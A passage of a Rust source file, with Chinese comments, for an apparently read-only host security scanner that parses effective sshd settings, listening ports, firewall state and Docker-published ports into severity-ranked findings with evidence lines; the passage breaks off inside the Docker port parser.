//! 机器层的安全事实：SSH 生效配置、监听端口、防火墙、cron 持久化。
//!
//! 这一层只做两件事：**读出真实状态**，**按 ADR-010 的判据给出 finding**。
//! 不修、不评分、不扫 CVE、不代替 fail2ban。
//!
//! 四处容易做错的地方，都在下面各自的位置写了原因：
//!
//! 1. sshd 的配置是「**第一次出现的值生效**」，而且 `Include` 出现在哪一行，
//!    被包含的文件就排在哪一行。Debian 12+ 把
//!    `Include /etc/ssh/sshd_config.d/*.conf` 放在文件开头，于是 conf.d 里的值
//!    **优先于主配置后面的行**。按「后者覆盖前者」（nginx 的语义）读会得出
//!    正好相反的结论：主配置写着 `PermitRootLogin no`，实际生效的是
//!    `50-cloud-init.conf` 里的 `yes`。
//! 2. `ss -ltnp` 的 IPv6 地址带方括号（`[::]:80`），要从右往左找最后一个 `:`
//!    切分；非 root 时没有 `users:` 那一段，不能当成解析失败。
//! 3. `iptables -S` 在 Debian 上通常只显示 Docker 自动加的规则，**不能**当作
//!    「有防火墙」的证据。判据顺序是 ufw → firewalld → nftables。
//! 4. Docker 的 published 端口走 `DOCKER` 链的 DNAT，**不进 INPUT**——防火墙
//!    「默认拒绝入站」对它无效。所以「ufw 开了」不等于「容器端口关了」，
//!    这条由 `docker-port-bypass` 单独报。

use crate::probe::{self, find_binary};
use serde::Serialize;
use std::path::{Path, PathBuf};
use std::sync::Arc;
use zaobot_tools::CommandRunner;

/// 主配置。sshd 的 `-f` 默认值就是它。
const MAIN_CONFIG: &str = "/etc/ssh/sshd_config";

/// `Include` 允许相对路径，相对的是这个目录（sshd_config(5)）。
const SSHD_DIR: &str = "/etc/ssh";

/// Include 的递归深度上限。正常配置最深两层，设这个上限是为了防止
/// `a.conf` 包含 `b.conf` 而 `b.conf` 又包含 `a.conf` 时栈溢出。
const MAX_DEPTH: u8 = 8;

/// 数据库端口。这几个绑在 `0.0.0.0` 上就是拖库的最短路径。
const DB_PORTS: [u16; 4] = [3306, 5432, 6379, 27017];

#[derive(Debug, Clone, Copy, PartialEq, Eq, Serialize)]
#[serde(rename_all = "lowercase")]
pub enum Severity {
    High,
    Medium,
    Low,
    Info,
}

impl Severity {
    /// 只用于排序：高危在前。不做评分——分数会让人追求数字而不是修问题。
    fn rank(self) -> u8 {
        match self {
            Severity::High => 0,
            Severity::Medium => 1,
            Severity::Low => 2,
            Severity::Info => 3,
        }
    }
}

#[derive(Debug, Clone, Serialize)]
pub struct Finding {
    /// 稳定 ID，前端按它做图标/分组，不要改
    pub id: &'static str,
    pub severity: Severity,
    pub title: String,
    /// 事实：读到了什么、在哪一行
    pub detail: String,
    /// 怎么办，具体到文件与指令
    pub advice: String,
    /// 原始配置行，让人自己核实。**必须非空**
    pub evidence: Vec<String>,
}

/// sshd 在配置里没写某项时用的值，取自 OpenSSH 手册的默认值。
///
/// **默认值只在这五个常量里写一次**：判据一律读 `SshEffective`，不自己补。
/// 一旦补默认值的代码散进判据，「为什么没配也算开」就没人能一句话答上来。
const DEFAULT_PERMIT_ROOT_LOGIN: &str = "prohibit-password";
const DEFAULT_PASSWORD_AUTH: &str = "yes";
const DEFAULT_PUBKEY_AUTH: &str = "yes";
const DEFAULT_PERMIT_EMPTY: &str = "no";
const DEFAULT_SSH_PORT: &str = "22";

/// 每个指令的**生效值**：sshd 实际按什么在跑。配置里没写的，按默认值填补。
///
/// 为什么要和 `SshFacts` 里那组 `Option<String>` 拆开：`PasswordAuthentication`
/// 没写时默认是 **yes**——配置值 `None` 加生效值 `"yes"` 才是完整的事实。
/// 只给 `None`，用户会以为「没开」，实际开着；于是同一份响应里判据说 yes、
/// 事实说 null，自相矛盾。
#[derive(Debug, Clone, Serialize)]
pub struct SshEffective {
    pub permit_root_login: String,
    pub password_auth: String,
    pub pubkey_auth: String,
    pub permit_empty: String,
    pub ports: Vec<String>,
    /// `None` = 没有限制（默认行为）
    pub allow_users: Option<String>,
}

impl Default for SshEffective {
    /// 一台从没改过 sshd 的机器就是这个形状。填充逻辑从这里起步，
    /// 所以默认值只有这一处定义。
    fn default() -> Self {
        Self {
            permit_root_login: DEFAULT_PERMIT_ROOT_LOGIN.to_string(),
            password_auth: DEFAULT_PASSWORD_AUTH.to_string(),
            pubkey_auth: DEFAULT_PUBKEY_AUTH.to_string(),
            permit_empty: DEFAULT_PERMIT_EMPTY.to_string(),
            ports: vec![DEFAULT_SSH_PORT.to_string()],
            allow_users: None,
        }
    }
}

impl SshEffective {
    /// 配置值 + OpenSSH 默认值 = 生效值。**唯一一处**补默认值的地方：
    /// 配置里写了就覆盖，没写就留着 `Default` 填好的默认值。
    fn from_facts(f: &SshFacts) -> Self {
        let d = Self::default();
        Self {
            permit_root_login: pick(&f.permit_root_login, d.permit_root_login),
            password_auth: pick(&f.password_auth, d.password_auth),
            pubkey_auth: pick(&f.pubkey_auth, d.pubkey_auth),
            permit_empty: pick(&f.permit_empty, d.permit_empty),
            // `Port` 没写时 sshd 监听 22；写了就是写的那几个，不能叠加默认的 22
            ports: if f.ports.is_empty() {
                d.ports
            } else {
                f.ports.clone()
            },
            allow_users: f.allow_users.clone(),
        }
    }
}

/// 配置里写了就用配置的，没写就用传进来的默认值。
fn pick(v: &Option<String>, default: String) -> String {
    match v {
        Some(v) => v.clone(),
        None => default,
    }
}

#[derive(Debug, Clone, Default, Serialize)]
pub struct SshFacts {
    /// 读了哪些文件（主配置 + 展开的 include），按读取顺序
    pub sources: Vec<String>,
    /// 配置里**写了什么**：`None` = 整个配置没这一条，不是「没开」
    pub permit_root_login: Option<String>,
    pub password_auth: Option<String>,
    pub pubkey_auth: Option<String>,
    pub permit_empty: Option<String>,
    pub ports: Vec<String>,
    pub allow_users: Option<String>,
    /// 配置值补上默认值之后的**生效值**：判据读它，前端也显示它。
    /// 与上面的字段并存是有意的——「没配」和「默认就是 yes」是两件事。
    pub effective: SshEffective,
    /// 每个生效值的来源文件与行号
    pub trails: Vec<String>,
}

#[derive(Debug, Clone, Serialize)]
pub struct PortBinding {
    /// 原始本地地址，例如 "0.0.0.0:22" / "[::]:80" / "127.0.0.1:6379"
    pub local: String,
    pub addr: String,
    pub port: u16,
    pub process: Option<String>,
    /// addr 是 0.0.0.0 或 ::（对所有网卡开放）
    pub exposed: bool,
}

#[derive(Debug, Clone, Serialize)]
pub struct FirewallFacts {
    /// "ufw" | "firewalld" | "nftables" | "iptables" | "none"
    pub kind: String,
    pub enabled: bool,
    /// 一句话，例如 "ufw 已启用，默认拒绝入站，3 条允许规则"
    pub summary: String,
    /// 原始输出摘要（前 20 行）
    pub detail: String,
}

#[derive(Debug, Clone, Serialize)]
pub struct SecurityReport {
    pub scanned_at: i64,
    pub ssh: SshFacts,
    pub ports: Vec<PortBinding>,
    pub firewall: FirewallFacts,
    pub findings: Vec<Finding>,
    /// `docker ps` 里发布到所有网卡的 (容器名, 原始端口串)；docker 不可用时为空。
    /// M9-02b 用它生成 docker-port-bypass；现在也随报告返回给防火墙页。
    pub docker_ports: Vec<(String, String)>,
}

/// 扫描机器层。只读：只有 `read_dir` / `read_to_string` 与带超时的只读命令。
pub async fn scan(runner: Arc<dyn CommandRunner>) -> SecurityReport {
    let ssh = read_ssh(&RealFs);

    let ss_out = match find_binary("ss") {
        Some(bin) => probe::text(&runner, &bin.to_string_lossy(), &["-ltnp"]).await,
        None => probe::text(&runner, "ss", &["-ltnp"]).await,
    };
    let ports = parse_ports(&ss_out);

    let mut firewall = read_firewall(&runner).await;
    let docker_ports = docker_exposed_ports(&runner).await;

    // 防火墙开着，但容器端口从另一条路进来了。这一栏的「默认拒绝入站」
    // 对 Docker 不成立，不点一句的话，用户会以为读到的是完整结论。
    if firewall.enabled && !docker_ports.is_empty() {
        firewall
            .summary
            .push_str("（注意：Docker 发布的端口不经过这里的规则）");
    }

    // cron 持久化：入侵者最常留下的痕迹之一。只读文件，不执行任何条目。
    let cron = read_cron(Path::new("/"));

    let mut findings = build_findings(&ssh, &ports, &firewall, &docker_ports);
    if let Some(f) = cron_finding(&cron) {
        findings.push(f);
    }

    // SSH 密钥/目录权限：只读元数据，不打开私钥文件；软链不跟随。
    let key_issues = scan_ssh_key_files(Path::new("/"));
    if let Some(f) = key_permissions_finding(&key_issues) {
        findings.push(f);
    }

    // 文件权限：/etc 世界可写与 SUID/SGID、临时目录缺 sticky。
    // 与密钥审计一样只读元数据，不打开文件、不修改权限。
    let fs_issues = scan_fs_permissions(Path::new("/"));
    if let Some(f) = fs_permissions_finding(&fs_issues) {
        findings.push(f);
    }

    // build_findings 内部已按严重度排过；追加 cron、密钥与文件权限问题后再排一次，
    // 保证整体有序。sort_by_key 是稳定排序，同严重度的既有顺序不会被打乱。
    findings.sort_by_key(|f| f.severity.rank());

    tracing::debug!(
        ssh_sources = ssh.facts.sources.len(),
        ports = ports.len(),
        firewall = %firewall.kind,
        cron_entries = cron.len(),
        key_issues = key_issues.len(),
        fs_issues = fs_issues.len(),
        findings = findings.len(),
        "安全扫描完成"
    );

    SecurityReport {
        scanned_at: crate::now(),
        ssh: ssh.facts,
        ports,
        firewall,
        findings,
        docker_ports,
    }
}

// ---------------------------------------------------------------------------
// 文件读取：抽成 trait 只为一件事——单元测试要能不碰真实的 /etc/ssh
// ---------------------------------------------------------------------------

trait SshFs {
    fn read(&self, path: &Path) -> Option<String>;
    fn list(&self, dir: &Path) -> Vec<String>;
}

struct RealFs;

impl SshFs for RealFs {
    fn read(&self, path: &Path) -> Option<String> {
        probe::read_text(path)
    }

    fn list(&self, dir: &Path) -> Vec<String> {
        probe::list_dir(dir)
    }
}

// ---------------------------------------------------------------------------
// SSH 配置
// ---------------------------------------------------------------------------

/// 一条生效的指令。`raw` 保留原始行，`evidence` 要用的就是它——
/// 「我说你有问题但我不给你看依据」是安全工具最忌讳的事。
#[derive(Debug, Clone)]
struct Setting {
    /// 归一化后的字段名，例如 `permit_root_login`
    key: &'static str,
    /// trim + lowercase 之后的值
    value: String,
    file: String,
    line: usize,
    raw: String,
}

impl Setting {
    fn origin(&self) -> String {
        format!("{}:{}", self.file, self.line)
    }

    /// 给人核实的证据行：`路径:行号: 原始内容`
    fn evidence(&self) -> String {
        format!("{}:{}: {}", self.file, self.line, self.raw)
    }
}

/// 一个字段的判定依据：显式设置就报文件与行号，没写就说明按哪个默认值算。
///
/// 「没写」必须说清楚是默认值——`PasswordAuthentication` 的默认值是 yes，
/// 把「配置里没有」当成「没开」是这类工具最常见的漏报。
fn value_note(s: Option<&Setting>, key: &str, default: &str) -> String {
    match s {
        Some(s) => format!("{key} = {}（来自 {}）", s.value, s.origin()),
        None => format!("{key} 未显式设置，按 OpenSSH 默认值 {default} 处理"),
    }
}

/// 解析结果。`facts` 是给界面/JSON 的，`settings` 带着来源信息给判据用。
pub struct SshScan {
    pub facts: SshFacts,
    settings: Vec<Setting>,
}

impl SshScan {
    fn get(&self, key: &str) -> Option<&Setting> {
        self.settings.iter().find(|s| s.key == key)
    }
}

/// 读主配置并按 `Include` 的位置递归展开。
///
/// 语义只有一句：**按文本出现顺序走，每个字段第一次出现的值胜出**。
/// 所以这里是「边走边记」，不是「读完再合并」。
fn read_ssh(fs: &dyn SshFs) -> SshScan {
    let mut walk = Walk {
        fs,
        sources: Vec::new(),
        settings: Vec::new(),
        ports: Vec::new(),
        notes: Vec::new(),
    };
    walk.visit(Path::new(MAIN_CONFIG), 0);

    let mut facts = SshFacts {
        sources: walk.sources,
        ..SshFacts::default()
    };

    // 字段与结构体字段一一对应，不按原样 dump 所有指令：
    // 一份 sshd_config 有上百行，全抄进 traces 等于没给信息。
    for s in &walk.settings {
        if s.key == "port" {
            // 多端口合并成一条 trail，见下面
            continue;
        }
        match s.key {
            "permit_root_login" => facts.permit_root_login = Some(s.value.clone()),
            "password_auth" => facts.password_auth = Some(s.value.clone()),
            "pubkey_auth" => facts.pubkey_auth = Some(s.value.clone()),
            "permit_empty" => facts.permit_empty = Some(s.value.clone()),
            "allow_users" => facts.allow_users = Some(s.value.clone()),
            _ => {}
        }
        facts
            .trails
            .push(format!("{} = {}（来自 {}）", s.key, s.value, s.origin()));
    }
    if !walk.ports.is_empty() {
        // sshd 允许写多条 `Port` 并且**全部**监听，这是「首次胜出」的唯一例外
        facts.ports = walk.ports.clone();
        if let Some(s) = walk.settings.iter().find(|s| s.key == "port") {
            facts.trails.push(format!(
                "port = {}（来自 {}）",
                walk.ports.join(", "),
                s.origin()
            ));
        }
    }
    facts.trails.extend(walk.notes);
    // 配置值只说明「写了什么」。判据与前端要的是「实际生效什么」，
    // 在这里一次性补成确定的值，别留给下游各自补默认值。
    facts.effective = SshEffective::from_facts(&facts);

    SshScan {
        facts,
        settings: walk.settings,
    }
}

struct Walk<'a> {
    fs: &'a dyn SshFs,
    /// 已读文件，按读取顺序。同时用来防 Include 环。
    sources: Vec<String>,
    settings: Vec<Setting>,
    ports: Vec<String>,
    /// 无法用「一行一个值」表达的事实，例如存在 Match 块
    notes: Vec<String>,
}

impl Walk<'_> {
    fn visit(&mut self, path: &Path, depth: u8) {
        if depth > MAX_DEPTH {
            return;
        }
        let name = path.to_string_lossy().to_string();
        // Include 环：同一个文件读第二次必然是重复内容，且能无限递归
        if self.sources.iter().any(|s| s == &name) {
            return;
        }
        let Some(text) = self.fs.read(path) else {
            return;
        };
        self.sources.push(name.clone());

        // `Match` 块一直延续到下一个 Match 或文件末尾，里面的指令只对
        // 满足条件的用户生效。把块里的 `PasswordAuthentication no` 当成全局值
        // 会得出「已关闭」的错误结论，所以整块跳过并留一条 note 说明。
        let mut in_match = false;

        for (idx, raw) in text.lines().enumerate() {
            let line = strip_comment(raw);
            if line.is_empty() {
                continue;
            }
            let Some((directive, value)) = split_directive(line) else {
                continue;
            };

            if directive.eq_ignore_ascii_case("match") {
                in_match = true;
                self.notes.push(format!(
                    "{name}:{} 起的 Match 块（{}）未纳入判定：块里的指令只对满足条件的用户生效",
                    idx + 1,
                    value
                ));
                continue;
            }
            if in_match {
                continue;
            }

            if directive.eq_ignore_ascii_case("include") {
                // 就地展开：这个位置决定了被包含文件里的值排在哪
                for included in self.expand(&value) {
                    self.visit(&included, depth + 1);
                }
                continue;
            }

            let Some(key) = tracked(&directive) else {
                continue;
            };
            // sshd 的 `Port` 可以出现多次且全部生效，其余字段首次胜出
            if key == "port" {
                let v = norm(&value);
                if !v.is_empty() && !self.ports.contains(&v) {
                    self.ports.push(v);
                }
                self.record(key, value, &name, idx + 1, raw);
                continue;
            }
            if self.settings.iter().any(|s| s.key == key) {
                continue;
            }
            self.record(key, value, &name, idx + 1, raw);
        }
    }

    fn record(&mut self, key: &'static str, value: String, file: &str, line: usize, raw: &str) {
        self.settings.push(Setting {
            key,
            value: norm(&value),
            file: file.to_string(),
            line,
            raw: raw.trim().to_string(),
        });
    }

    /// 展开 `Include` 的通配符。sshd 只支持 `*` 与 `?`，不支持 `[a-z]`，
    /// 所以不必引 glob 库：按目录 + 文件名匹配就够了。
    fn expand(&self, spec: &str) -> Vec<PathBuf> {
        let spec = spec.trim();
        if spec.is_empty() {
            return Vec::new();
        }
        // 相对路径相对 /etc/ssh
        let spec = if spec.starts_with('/') {
            spec.to_string()
        } else {
            format!("{SSHD_DIR}/{spec}")
        };

        let wildcard = spec.contains('*') || spec.contains('?');
        if !wildcard {
            let p = PathBuf::from(&spec);
            // 匹配不到不是错误，只是这个 Include 什么也没带进来
            return if p.is_file() { vec![p] } else { Vec::new() };
        }

        let (dir, pat) = match spec.rfind('/') {
            Some(i) => (spec[..i].to_string(), spec[i + 1..].to_string()),
            None => (SSHD_DIR.to_string(), spec.clone()),
        };
        let dir = if dir.is_empty() { "/".to_string() } else { dir };

        let mut out: Vec<PathBuf> = self
            .fs
            .list(Path::new(&dir))
            .into_iter()
            .filter(|n| glob_match(pat.as_bytes(), n.as_bytes()))
            .map(|n| Path::new(&dir).join(n))
            .collect();
        out.sort(); // sshd 按文件名字典序展开
        out
    }
}

/// 去掉 `#` 之后的内容。配置文件里的 `#` 只会是注释起始。
fn strip_comment(line: &str) -> &str {
    line.split('#').next().unwrap_or("").trim()
}

/// 拆出 `指令 值`。`PasswordAuthentication=yes` 与
/// `PasswordAuthentication = yes` 都合法，都得认。
fn split_directive(line: &str) -> Option<(String, String)> {
    let head_end = line.find(char::is_whitespace).unwrap_or(line.len());
    let head = &line[..head_end];
    let rest = line[head_end..].trim();
    let (key, value) = match head.split_once('=') {
        Some((k, v)) if !k.is_empty() => {
            let v = if rest.is_empty() {
                v.trim().to_string()
            } else {
                format!("{} {}", v.trim(), rest)
            };
            (k.to_string(), v)
        }
        _ => {
            let v = rest.strip_prefix('=').map(str::trim).unwrap_or(rest);
            (head.to_string(), v.to_string())
        }
    };
    let key = key.trim();
    if key.is_empty() {
        return None;
    }
    Some((key.to_string(), value.trim().trim_matches('"').to_string()))
}

/// 只跟踪判据用得到的字段。其余指令读到了也不记——
/// 记了也没人看，只会把 trails 变成配置文件的第二份拷贝。
fn tracked(directive: &str) -> Option<&'static str> {
    let d = directive.to_ascii_lowercase();
    Some(match d.as_str() {
        "permitrootlogin" => "permit_root_login",
        "passwordauthentication" => "password_auth",
        "pubkeyauthentication" => "pubkey_auth",
        "permitemptypasswords" => "permit_empty",
        "port" => "port",
        "allowusers" => "allow_users",
        _ => return None,
    })
}

fn norm(v: &str) -> String {
    v.trim().trim_matches('"').to_ascii_lowercase()
}

/// `*` / `?` 通配。手写十行比引一个 glob 依赖划算，也避免
/// 引入 `[a-z]` 这类 sshd 根本不支持的语法造成「多匹配」。
fn glob_match(pat: &[u8], name: &[u8]) -> bool {
    match (pat.first(), name.first()) {
        (None, None) => true,
        (Some(b'*'), _) => {
            glob_match(&pat[1..], name) || (!name.is_empty() && glob_match(pat, &name[1..]))
        }
        (Some(b'?'), Some(_)) => glob_match(&pat[1..], &name[1..]),
        (Some(a), Some(b)) if a == b => glob_match(&pat[1..], &name[1..]),
        _ => false,
    }
}

// ---------------------------------------------------------------------------
// 监听端口
// ---------------------------------------------------------------------------

/// 解析 `ss -ltnp`。只认 `LISTEN` 行，非 root 时没有 `users:` 段也照常解析。
fn parse_ports(text: &str) -> Vec<PortBinding> {
    let mut out: Vec<PortBinding> = Vec::new();
    for line in text.lines() {
        // 用 split_whitespace 而不是按列切：`ss` 靠空格对齐，
        // 列宽变化时按固定位置切会错位
        let cols: Vec<&str> = line.split_whitespace().collect();
        if cols.len() < 4 || cols[0] != "LISTEN" {
            continue;
        }
        let local = cols[3];
        let Some((addr, port)) = split_local_addr(local) else {
            continue;
        };
        let process = cols.get(5).and_then(|c| process_name(c));
        out.push(PortBinding {
            local: local.to_string(),
            exposed: is_exposed(&addr),
            addr,
            port,
            process,
        });
    }
    // 端口升序；同端口不同地址（0.0.0.0 与 [::]）按地址排，保证输出稳定
    out.sort_by(|a, b| a.port.cmp(&b.port).then_with(|| a.addr.cmp(&b.addr)));
    out
}

/// `0.0.0.0:22` / `[::]:80` / `[::1]:631` → (addr, port)。
///
/// 从右往左找最后一个 `:`：IPv6 地址自己带一堆冒号，从左切必错。
fn split_local_addr(local: &str) -> Option<(String, u16)> {
    let (addr, port) = local.rsplit_once(':')?;
    let port: u16 = port.parse().ok()?;
    let addr = addr.trim_start_matches('[').trim_end_matches(']');
    let addr = if addr.is_empty() {
        return None;
    } else {
        addr.to_string()
    };
    Some((addr, port))
}

/// `users:(("sshd",pid=812,fd=3))` → `sshd`。
/// 同一个端口可能有多个进程（SO_REUSEPORT），去重后用逗号连起来。
fn process_name(col: &str) -> Option<String> {
    if !col.starts_with("users:") {
        return None;
    }
    let mut names: Vec<&str> = Vec::new();
    // 引号内是进程名，引号外是 pid/fd 之类的结构
    for (i, seg) in col.split('"').enumerate() {
        if i % 2 == 1 && !seg.is_empty() && !names.contains(&seg) {
            names.push(seg);
        }
    }
    (!names.is_empty()).then(|| names.join(","))
}

fn is_exposed(addr: &str) -> bool {
    // `*` 是 ss 在某些版本上对通配地址的写法，同样是对所有网卡开放
    matches!(addr, "0.0.0.0" | "::" | "*")
}

// ---------------------------------------------------------------------------
// 防火墙
// ---------------------------------------------------------------------------

/// 四条命令的原始输出。`None` = 命令没跑起来（没装 / 不能在当前身份下执行）。
struct RawFirewall<'a> {
    ufw: Option<&'a str>,
    firewalld_state: Option<&'a str>,
    firewalld_all: Option<&'a str>,
    nft: Option<&'a str>,
    iptables: Option<&'a str>,
}

async fn read_firewall(runner: &Arc<dyn CommandRunner>) -> FirewallFacts {
    // 用绝对路径而不是裸命令名：面板由 systemd 拉起，PATH 里常常没有
    // /usr/sbin，而 ufw / nft / iptables 恰恰都在那儿。
    let ufw = call(runner, "ufw", &["status", "verbose"]).await;
    let fw_state = call(runner, "firewall-cmd", &["--state"]).await;
    let fw_all = call(runner, "firewall-cmd", &["--list-all"]).await;
    let nft = call(runner, "nft", &["list", "ruleset"]).await;
    // iptables 只作为佐证：Debian 上它通常只有 Docker 自动加的几条链
    let ipt = call(runner, "iptables", &["-S"]).await;

    classify_firewall(&RawFirewall {
        ufw: ufw.as_deref(),
        firewalld_state: fw_state.as_deref(),
        firewalld_all: fw_all.as_deref(),
        nft: nft.as_deref(),
        iptables: ipt.as_deref(),
    })
}

/// 跑一条只读命令，返回 stdout+stderr 合并后的文本。
async fn call(runner: &Arc<dyn CommandRunner>, prog: &str, args: &[&str]) -> Option<String> {
    let bin = find_binary(prog)
        .map(|p| p.to_string_lossy().to_string())
        .unwrap_or_else(|| prog.to_string());
    probe::run(runner, &bin, args)
        .await
        .map(|o| format!("{}{}", o.stdout, o.stderr))
}

/// ufw → firewalld → nftables → iptables。
///
/// 注意这里**不是**「第一个有响应就收工」：ufw 写着 `Status: inactive` 只说明
/// ufw 不接管这台机器，不代表没有别的东西在过滤（宝塔就是把规则直接塞进
/// nftables 的 ip filter 表里，ufw 仍然是 inactive）。所以 ufw 未启用时继续看
/// nftables，只有确认入站真的没人管，才判 `enabled: false`。
fn classify_firewall(raw: &RawFirewall) -> FirewallFacts {
    let detail = firewall_detail(raw);
    // 探测到但没生效的东西，最后一并写进 summary。用户需要知道「装了但没开」
    // 和「根本没装」是两件事。
    let mut notes: Vec<String> = Vec::new();

    // 1. ufw。只有出现 `Status:` 才算拿到结论——非 root 时它打的是
    //    "ERROR: You need to be root"，那不是结论，别当成 inactive。
    let ufw = raw.ufw.unwrap_or("");
    if ufw.contains("Status: active") {
        let n = ufw_rule_count(ufw);
        let summary = if ufw_denies_inbound(ufw) {
            format!("ufw 已启用，默认拒绝入站，{n} 条规则")
        } else {
            format!("ufw 已启用，但默认放行入站，{n} 条规则")
        };
        return FirewallFacts {
            kind: "ufw".into(),
            enabled: true,
            summary,
            detail,
        };
    }
    let ufw_inactive = ufw.contains("Status: inactive");
    if ufw_inactive {
        notes.push("ufw 已安装但未启用".into());
    }

    // 2. firewalld
    if let Some(state) = raw.firewalld_state {
        let s = state.trim();
        if s.eq_ignore_ascii_case("running") {
            let n = fw_all_count(raw.firewalld_all.unwrap_or(""));
            let summary = match fw_all_zone(raw.firewalld_all.unwrap_or("")) {
                Some(z) => format!("firewalld 运行中（zone {z}），放行 {n} 项服务/端口"),
                None => format!("firewalld 运行中，放行 {n} 项服务/端口"),
            };
            return FirewallFacts {
                kind: "firewalld".into(),
                enabled: true,
                summary,
                detail,
            };
        }
        if s.eq_ignore_ascii_case("not running") {
            notes.push("firewalld 已安装但未运行".into());
        }
    }

    // 3. nftables。非 root 时 `nft list ruleset` 报权限错误，
    //    那是「读不到」而不是「没有规则」，继续往下试。
    let mut nft_chains = 0usize;
    if let Some(text) = raw
        .nft
        .filter(|t| !t.contains("Operation not permitted") && !t.contains("must be root"))
    {
        let (chains, inbound_denied) = analyze_nft(text);
        nft_chains = chains;
        if inbound_denied {
            return FirewallFacts {
                kind: "nftables".into(),
                enabled: true,
                summary: format!("nftables 有 {chains} 张链，入站默认拒绝"),
                detail,
            };
        }
        // 有链 ≠ 有防护。宝塔那种只往链里塞「按 IP 集合 drop」的黑名单，
        // 策略仍是 ACCEPT：新开的端口照样直接暴露，这正是 ADR 说的
        // 「有规则但默认策略是 ACCEPT」。
        notes.push(if chains > 0 {
            format!("nftables 有 {chains} 张链，但入站默认策略是 ACCEPT（黑名单不挡新端口）")
        } else {
            "nftables 规则集是空的".into()
        });
    }

    // 4. iptables：只在**确认存在 `-P INPUT DROP`** 时才敢说「有防火墙」。
    //    Docker 会往 iptables 里塞一堆链，但它不改 INPUT 的默认策略，
    //    所以「有规则」不能当证据，「默认策略是 DROP」可以。
    if raw
        .iptables
        .is_some_and(|t| t.lines().any(|l| l.trim() == "-P INPUT DROP"))
    {
        return FirewallFacts {
            kind: "iptables".into(),
            enabled: true,
            summary: "iptables 的 INPUT 默认策略是 DROP".into(),
            detail,
        };
    }

    let kind = if ufw_inactive {
        "ufw"
    } else if nft_chains > 0 {
        "nftables"
    } else {
        "none"
    };
    FirewallFacts {
        kind: kind.into(),
        enabled: false,
        summary: if notes.is_empty() {
            "没发现任何生效的主机防火墙".into()
        } else {
            notes.join("；")
        },
        detail,
    }
}

/// nft 规则集里能得出的两件事：有几张链、入站是否默认拒绝。
///
/// 只看 `type filter hook input ... policy drop`。链的数量不能当判据——
/// 宝塔/Docker 都会留下大量链，但入站策略仍是 accept。
fn analyze_nft(text: &str) -> (usize, bool) {
    let mut chains = 0;
    let mut in_input_hook = false;
    let mut inbound_denied = false;
    for line in text.lines() {
        let t = line.trim();
        if t.starts_with("chain ") {
            chains += 1;
            in_input_hook = false;
        } else if t.contains("hook input") {
            in_input_hook = true;
            if t.contains("policy drop") {
                inbound_denied = true;
            }
        } else if in_input_hook {
            if t.contains("policy drop") {
                inbound_denied = true;
            }
            if t == "}" {
                in_input_hook = false;
            }
        }
    }
    (chains, inbound_denied)
}

/// detail 保留每条命令的原始输出，最多 20 行。用 `命令: 内容` 前缀，
/// 这样即使只有一眼，也能看出结论是从哪来的。
fn firewall_detail(raw: &RawFirewall) -> String {
    const MAX: usize = 20;
    let mut lines: Vec<String> = Vec::new();
    let push = |label: &str, text: Option<&str>, lines: &mut Vec<String>| match text {
        None => lines.push(format!("{label}: 未安装或不可执行")),
        Some(t) if t.trim().is_empty() => lines.push(format!("{label}: （空输出）")),
        Some(t) => {
            for l in t.lines().take(MAX) {
                lines.push(format!("{label}: {}", l.trim_end()));
            }
        }
    };
    push("ufw status verbose", raw.ufw, &mut lines);
    push("firewall-cmd --state", raw.firewalld_state, &mut lines);
    push("firewall-cmd --list-all", raw.firewalld_all, &mut lines);
    push("nft list ruleset", raw.nft, &mut lines);
    push("iptables -S", raw.iptables, &mut lines);
    lines.truncate(MAX);
    lines.join("\n")
}

/// 数规则行。不能只匹配 ` ALLOW `：`Default: deny (incoming), allow (outgoing)`
/// 这一行也含 allow，但它是对默认策略的说明，不是规则。
/// 规则行的形状是 `22/tcp ALLOW IN Anywhere`——动作后面一定紧跟 IN/OUT/FWD。
fn ufw_rule_count(text: &str) -> usize {
    text.lines()
        .filter(|l| {
            let t: Vec<String> = l
                .split_whitespace()
                .map(|w| w.to_ascii_uppercase())
                .collect();
            t.windows(2).any(|w| {
                matches!(w[0].as_str(), "ALLOW" | "DENY" | "REJECT" | "LIMIT")
                    && matches!(w[1].as_str(), "IN" | "OUT" | "FWD")
            })
        })
        .count()
}

/// `Default: deny (incoming), allow (outgoing)` → true
fn ufw_denies_inbound(text: &str) -> bool {
    text.lines()
        .find(|l| l.trim_start().starts_with("Default:"))
        .map(|l| {
            let l = l.to_ascii_lowercase();
            l.contains("deny (incoming)") || l.contains("reject (incoming)")
        })
        .unwrap_or(false)
}

/// `services: ssh dhcpv6-client` + `ports: 80/tcp 443/tcp` 的条目总数
fn fw_all_count(text: &str) -> usize {
    let mut n = 0;
    for line in text.lines() {
        let t = line.trim();
        for key in ["services:", "ports:", "sources:"] {
            if let Some(rest) = t.strip_prefix(key) {
                n += rest.split_whitespace().filter(|x| !x.is_empty()).count();
            }
        }
    }
    n
}

/// `--list-all` 的第一行是 `public (active)`
fn fw_all_zone(text: &str) -> Option<String> {
    text.lines()
        .map(str::trim)
        .find(|l| l.ends_with("(active)"))
        .map(|l| l.trim_end_matches("(active)").trim().to_string())
}

// ---------------------------------------------------------------------------
// Docker 发布的端口
// ---------------------------------------------------------------------------

/// `docker ps` 里发布到所有网卡的端口。返回 (容器名, 原始端口串)。
/// docker 不存在或没权限时返回空——不是错误。
///
/// 为什么要单独探这一项：容器端口不是 `ss` 意义上的「本机监听」。Docker 在
/// nat 表里把宿主机端口 DNAT 给容器，报文直接进 FORWARD/DOCKER 链，
/// **不经过 INPUT**。所以 ufw 的「默认拒绝入站」对它们完全无效——
/// 用户照着 `no-firewall` 的建议开了 ufw，风险一点没降。
///
/// 这里用裸 `docker` 而不是 `find_binary` 的绝对路径：docker 装在
/// /usr/bin（systemd 的 PATH 一定有），拿绝对路径反而让测试无法按程序名打桩。
async fn docker_exposed_ports(runner: &Arc<dyn CommandRunner>) -> Vec<(String, String)> {
    // 用 argv 传参，不拼 shell。`{{.Names}}` 在 Rust 字符串里是普通字符，
    // 只有经过 shell 才需要转义。
    let out = probe::run(
        runner,
        "docker",
        &["ps", "--format", "{{.Names}}|{{.Ports}}"],
    )
    .await;

    // 没装 docker、面板进程不在 docker 组、daemon 没起来、命令超时——
    // 一律是「没拿到」，不是错误。探不到就不报，绝不凭空造一条 finding。
    match out {
        Some(o) if o.success() => parse_docker_ports(&o.stdout),
        _ => Vec::new(),
    }
}

/// 解析 `docker ps --format '{{.Names}}|{{.Ports}}'`。
///
/// `docker ps`（不带 `-a`）只列 running，停掉的容器没有 DNAT 规则，本来也不该报。
fn parse_docker_ports(text: &str) -> Vec<(String, String)> {
    let mut out: Vec<(String, String)> = Vec::new();
    for line in text.lines() {
